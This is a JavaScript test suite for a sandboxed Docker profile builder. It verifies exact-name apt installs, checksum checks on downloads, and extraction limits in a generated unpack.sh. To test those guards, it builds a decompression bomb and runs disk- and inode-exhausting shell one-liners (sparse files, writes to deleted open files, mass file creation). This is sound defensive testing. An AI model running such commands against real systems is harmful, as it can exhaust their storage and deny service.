});

test("packages install by exact name only: the script refuses apt patterns and checks what apt marked manual", () => {
  const script = compileProfile(validateProfileRecipe({ ...minimal, packages: ["netcat-openbsd"] })).packagesContext["install-packages.sh"];
  // Every name must be in apt-cache pkgnames (exact, real packages; no pure virtual ones) before apt sees it.
  assert.match(script, /apt-cache pkgnames \| LC_ALL=C sort -u > "\$known"/);
  assert.match(script, /missing="\$\(LC_ALL=C sort -u "\$list" \| LC_ALL=C comm -23 - "\$known"\)"/);
  // Afterwards, packages newly marked manual must all be listed ones.
  assert.match(script, /apt-mark showmanual \| LC_ALL=C sort -u \| LC_ALL=C comm -23 - "\$before" \| LC_ALL=C comm -23 - "\$listed"/);
  assert.ok(script.indexOf('comm -23 - "$known"') < script.indexOf("apt-get install"), "checked before installing");
});

test("a variant reaches only a driver that declares support for it", async () => {
  const plain = {
    kind: "browser",
    probe: async () => ({ available: true, kind: "browser", capabilities: [] }),
    open: async () => assert.fail("a variant must not reach a driver without supportsVariants"),
  };
  const service = new ComputerUseService({ targets: [{ id: "t", enabled: true, driver: plain }], authorize: () => "allow" });
  try {
    await assert.rejects(service.open({ ownerId: "o", actorId: "a", role: "agent" }, "t", undefined, { variant: "x" }), { code: "invalid_request" });
  } finally {
    await service.dispose();
  }
});

test("names that would collide with another image's tag are reserved", () => {
  const reserved = 'is reserved (base, default, builder, none, local, names starting "w" + 12 hex digits + "-", and names ending "-packages")';
  for (const name of ["w0123456789ab-blender", "blender-packages", "base"])
    assert.deepEqual(issuesOf({ ...minimal, name }), [`name: ${JSON.stringify(name)} ${reserved}`]);
  // Close but not colliding: fine.
  for (const name of ["w0123456789a-x", "wxyz", "packages", "my-packages-x"]) assert.equal(validateProfileRecipe({ ...minimal, name }).name, name);
});

// ── The downloads are checked inside the build too (M-19) ──────────────

const sha = (text) => createHash("sha256").update(text).digest("hex");
const withDownloads = (...bodies) => ({
  ...minimal,
  downloads: bodies.map((body, i) => ({ url: `https://example.com/${i}.tgz`, sha256: sha(body), dest: `d${i}`, unpack: "file", filename: `f${i}` })),
});
const runVerify = (script, sums, dir) =>
  new Promise((resolve) =>
    execFile("/bin/sh", ["-eu", script, "verify", sums, dir], (error, stdout, stderr) => resolve({ code: error ? (error.code ?? 1) : 0, stdout, stderr })),
  );
/** A compiled profile's verify inputs, as the build would see them: its sums file and a downloads directory holding `files`. */
async function verifyInputs(recipe, files) {
  const dir = await mkdtemp(join(tmpdir(), "cu-verify-"));
  const compiled = compileProfile(recipe);
  const script = join(dir, "unpack.sh");
  const sums = join(dir, "downloads.sha256");
  const downloads = join(dir, "downloads");
  await writeFile(script, compiled.profileContext["callboard/unpack.sh"]);
  await writeFile(sums, compiled.profileContext["recipe/downloads.sha256"]);
  await mkdir(downloads);
  await writeFile(join(downloads, ".keep"), "");
  for (const [name, body] of Object.entries(files)) await writeFile(join(downloads, name), body);
  return { dir, run: () => runVerify(script, sums, downloads) };
}

test("the profile context carries the recipe's SHA-256s, and the build checks them before anything reads a download", () => {
  const compiled = compileProfile(withDownloads("one", "two"));
  assert.equal(compiled.profileContext["recipe/downloads.sha256"], `${sha("one")}  0\n${sha("two")}  1\n`);
  assert.equal(compileProfile(minimal).profileContext["recipe/downloads.sha256"], "");
  const lines = instructions(PROFILE_DOCKERFILE);
  const verify = lines.indexOf('RUN ["/bin/sh", "-eu", "/callboard-build/unpack.sh", "verify", "/callboard-recipe/downloads.sha256", "/callboard-downloads"]');
  assert.ok(verify > 0, "the verify step");
  assert.ok(verify > lines.indexOf("COPY downloads/ /callboard-downloads/"), "after the downloads are in");
  assert.ok(verify > lines.indexOf("COPY recipe/downloads.sha256 /callboard-recipe/downloads.sha256"), "after the sums are in");
  assert.ok(verify < lines.findIndex((l) => l.includes('unpack.sh", "prepare"')), "before prepare");
  assert.ok(verify < lines.findIndex((l) => l.includes('unpack.sh", "unpack"')), "before unpack");
  // A step that fails the build: nothing may swallow the check's exit status.
  assert.ok(!/\|\|\s*true/.test(compiled.profileContext["callboard/unpack.sh"]), "no || true in unpack.sh");
});

test("unpack.sh verify: the approved bytes pass; tampered, missing, extra or malformed ones fail the step", async () => {
  const recipe = withDownloads("one", "two");
  const cases = [
    ["approved", { 0: "one", 1: "two" }, 0, /verified 2 download/],
    ["tampered", { 0: "one", 1: "tw0" }, 1, /does not match its approved SHA-256/],
    ["missing", { 0: "one" }, 1, /not exactly the recipe's/],
    ["extra", { 0: "one", 1: "two", 2: "three" }, 1, /not exactly the recipe's/],
  ];
  for (const [what, files, code, message] of cases) {
    const { dir, run } = await verifyInputs(recipe, files);
    try {
      const result = await run();
      assert.equal(result.code === 0 ? 0 : 1, code, `${what}: ${result.stderr}`);
      assert.match(result.stdout + result.stderr, message, what);
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  }
  const none = await verifyInputs(minimal, {});
  try {
    assert.equal((await none.run()).code, 0, "no downloads");
  } finally {
    await rm(none.dir, { recursive: true, force: true });
  }
  const bad = await verifyInputs(minimal, {});
  try {
    await writeFile(join(bad.dir, "downloads.sha256"), "not a checksum line\n");
    const result = await bad.run();
    assert.notEqual(result.code, 0);
    assert.match(result.stderr, /not checksum lines/);
  } finally {
    await rm(bad.dir, { recursive: true, force: true });
  }
});

test("profileBuildResourceArgs: overrides within bounds; nonsense refused", () => {
  const args = profileBuildResourceArgs({ memoryMb: 1024, cpus: 0.5, processes: 256, fileBytes: 2 ** 30 });
  assert.deepEqual(args, [
    "--memory",
    "1024m",
    "--memory-swap",
    "1024m",
    "--cpu-period",
    "100000",
    "--cpu-quota",
    "50000",
    "--ulimit",
    "nproc=256:256",
    "--ulimit",
    `fsize=${2 ** 30}:${2 ** 30}`,
  ]);
  for (const bad of [{ memoryMb: 0 }, { memoryMb: 1.5 }, { cpus: 0 }, { cpus: Number.NaN }, { processes: 1 }, { fileBytes: -1 }, { memoryMb: "4g" }])
    assert.throws(() => profileBuildResourceArgs(bad), { code: "invalid_request" }, JSON.stringify(bad));
});

/**
 * unpack.sh's extraction checks, run here with dash: its `declared` (what an
 * archive's listing says) and `guarded` (a deadline and a disk watch) are
 * lifted from the generated script itself. The whole script, as the desktop
 * user inside a real build, is in the Docker test (backend).
 */
test(
  "unpack.sh: archives are measured before extraction, and extraction is bounded by disk and time",
  { skip: !existsSync("/bin/dash") && "needs dash" },
  async () => {
    const script = compileProfile(withDownloads("one")).profileContext["callboard/unpack.sh"];
    const lib = script.slice(script.indexOf("max_bytes="), script.indexOf("\nentries=0\n"));
    assert.ok(lib.includes("guarded()") && lib.includes("declared()"));
    const dir = await mkdtemp(join(tmpdir(), "cu-unpack-budget-"));
    try {
      const sh = async (body) => {
        await writeFile(join(dir, "t.sh"), `${lib}\n${body}\n`);
        return new Promise((resolve) =>
          execFile("/bin/dash", ["t.sh"], { cwd: dir, timeout: 60_000 }, (error, stdout, stderr) =>
            resolve({ code: error ? (error.code ?? 1) : 0, stdout, stderr }),
          ),
        );
      };
      await mkdir(join(dir, "src", "a", "b"), { recursive: true });
      await writeFile(join(dir, "src", "a", "b", "f.txt"), "hello\n");
      const tar = (args) => new Promise((resolve, reject) => execFile("tar", args, { cwd: dir }, (error) => (error ? reject(error) : resolve())));
      await tar(["-czf", "ok.tar.gz", "src"]);
      // 300 MB of zeros: a few hundred KiB compressed, far past the ratio.
      await writeFile(join(dir, "zeros"), Buffer.alloc(300_000_000));
      await tar(["-czf", "bomb.tar.gz", "zeros"]);
      await rm(join(dir, "zeros"));
      const declared = async (kind, file) => (await sh(`declared ${kind} ${file}`)).stdout.trim();
      assert.equal(await declared("tar.gz", "ok.tar.gz"), "4 6 4");
      const [entries, bytes] = (await declared("tar.gz", "bomb.tar.gz")).split(" ").map(Number);
      assert.equal(entries, 1);
      assert.equal(bytes, 300_000_000);
      assert.ok(bytes > PROFILE_BUILD_LIMITS.ratioFloorBytes);
      // Not an archive: nothing declared, which the script refuses.
      assert.equal(await declared("tar.gz", "t.sh"), "");
      await mkdir(join(dir, "out"));
      // The watched filesystem is out/ here (in a build, /): what a command adds to it is measured.
      // The test seam: a reaper that stops only the command (via its timeout), never anything else of anyone's.
      const seam = 'g_marked=1\ng_alive() { kill -0 "$g_pid" 2>/dev/null; }\ng_kill_all() { kill -TERM "$g_pid" 2>/dev/null; }';
      const guarded = (body) => sh(`guard_root=out\n${seam}\n${body}; echo "status $?"`);
      // Slack so large the free-space drop never trips (other writers share this machine's disk).
      const noSlack = 1024 ** 3;
      const mib = 20;
      const allow = mib * 1024;
      // Generous: other processes on this machine create and remove files too.
      const files = 200_000;
      // Positive control: a plain write within the budget passes.
      const within = await guarded(`guarded ${allow} ${files} 0 ${noSlack} 30 setup -- sh -c 'head -c 5000000 /dev/zero > out/ok'`);
      assert.match(within.stdout, /status 0/, within.stderr);
      // A plain write past it is stopped while it runs.
      const plain = await guarded(`guarded ${allow} ${files} 0 ${noSlack} 30 setup -- sh -c 'head -c 60000000 /dev/zero > out/plain; sleep 20'`);
      assert.match(plain.stderr, new RegExp(`setup: wrote more than ${mib} MiB; stopped`));
      assert.match(plain.stdout, /status 1/);
      // A sparse file takes almost no blocks, but counts at its apparent size (what a layer commit makes of it).
      const sparse = await guarded(`guarded ${allow} ${files} 0 ${noSlack} 30 setup -- sh -c 'truncate -s 4G out/sparse; sleep 20'`);
      assert.match(sparse.stderr, new RegExp(`setup: wrote more than ${mib} MiB; stopped`));
      assert.match(sparse.stdout, /status 1/);
      // A file deleted while still open is on no path, but takes disk: the free-space watch sees it.
      // A file deleted while still open is on no path: the free-space floor stops it (here 200 MiB below what is free now).
      const ghost = await guarded(
        `floor=$(($(df -Pk out | awk 'NR == 2 { print $4 }') - 204800)); guarded ${allow} ${files} "$floor" ${noSlack} 30 setup -- sh -c 'exec 3>out/ghost; rm out/ghost; head -c 600000000 /dev/zero >&3; sleep 20'`,
      );
      assert.match(ghost.stderr, /setup: took the disk below \d+ MiB free; stopped/);
      assert.match(ghost.stdout, /status 1/);
      // Done before the first look: the check after it exits still refuses what it left.
      const quick = await guarded(`guarded ${allow} ${files} 0 ${noSlack} 30 setup -- truncate -s 4G out/quick`);
      assert.match(quick.stderr, new RegExp(`setup: (left|wrote) more than ${mib} MiB; stopped`));
      assert.match(quick.stdout, /status 1/);
      const slow = await guarded(`guarded ${allow} ${files} 0 ${noSlack} 1 setup -- sleep 20`);
      assert.match(slow.stderr, /setup: took longer than 1 seconds; stopped/);
      assert.match(slow.stdout, /status 1/);
      assert.match((await guarded(`guarded ${allow} ${files} 0 ${noSlack} 10 unpack -- true`)).stdout, /status 0/);
      assert.match((await guarded(`guarded ${allow} ${files} 0 ${noSlack} 10 unpack -- sh -c 'exit 3'`)).stdout, /status 3/);
      assert.match((await guarded(`guarded ${allow} ${files} 0 ${noSlack} 10 unpack true`)).stderr, /usage/);
      // Without the marker (and so without the seam), it refuses before running anything.
      const unmarked = await sh(`guard_root=out\nguarded ${allow} ${files} 0 ${noSlack} 10 unpack -- touch out/ran; echo "status $?"`);
      assert.match(unmarked.stderr, /unpack: not inside a marked Callboard build; refusing to run/);
      assert.match(unmarked.stdout, /status 1/);
      assert.ok(!existsSync(join(dir, "out", "ran")));
      // The free-space drop, with slack: 1 GB to a deleted file against 20 MiB + 300 MiB.
      const dropped = await guarded(
        `guarded ${allow} ${files} 0 307200 30 setup -- sh -c 'exec 3>out/g2; rm out/g2; head -c 1000000000 /dev/zero >&3; sleep 20'`,
      );
      assert.match(dropped.stderr, /setup: took more than 320 MiB of disk; stopped/);
      assert.match(dropped.stdout, /status 1/);
      // Files: the inode watch runs in its own fast loop, whatever the size walk is doing.
      const many = await guarded(`guarded ${allow} 5000 0 ${noSlack} 30 setup -- sh -c 'mkdir out/many && cd out/many && seq 1 50000 | xargs touch; sleep 20'`);
      assert.match(many.stderr, /setup: made more than 5000 files; stopped/);
      assert.match(many.stdout, /status 1/);
      // A directory the measurer cannot read (here the test is not root; in a build the watcher is,
      // and sees into it): the step fails closed, never counts it as nothing.
      const hidden = await guarded(
        `guarded ${allow} ${files} 0 ${noSlack} 30 setup -- sh -c 'mkdir out/hid && truncate -s 4G out/hid/s1 out/hid/s2 && chmod 000 out/hid'`,
      );
      assert.match(hidden.stderr, /setup: (left a filesystem that could not be measured|wrote more than|left more than)/);
      assert.match(hidden.stdout, /status 1/);
    } finally {
      // Only what this test made, file by file: no recursive delete.
      for (const file of [
        "t.sh",
        "ok.tar.gz",
        "bomb.tar.gz",
        "zeros",
        "src/a/b/f.txt",
        ...["ok", "plain", "sparse", "ghost", "g2", "quick"].map((f) => `out/${f}`),
      ])
        await unlink(join(dir, file)).catch(() => {});
      await chmod(join(dir, "out/hid"), 0o700).catch(() => {});
      for (const file of ["out/hid/s1", "out/hid/s2"]) await unlink(join(dir, file)).catch(() => {});
      for (let i = 1; i <= 50000; i++) await unlink(join(dir, "out/many", String(i))).catch(() => {});
      for (const sub of ["src/a/b", "src/a", "src", "out/hid", "out/many", "out"]) await rmdir(join(dir, sub)).catch(() => {});
      await rmdir(dir).catch(() => {});
    }
  },
);
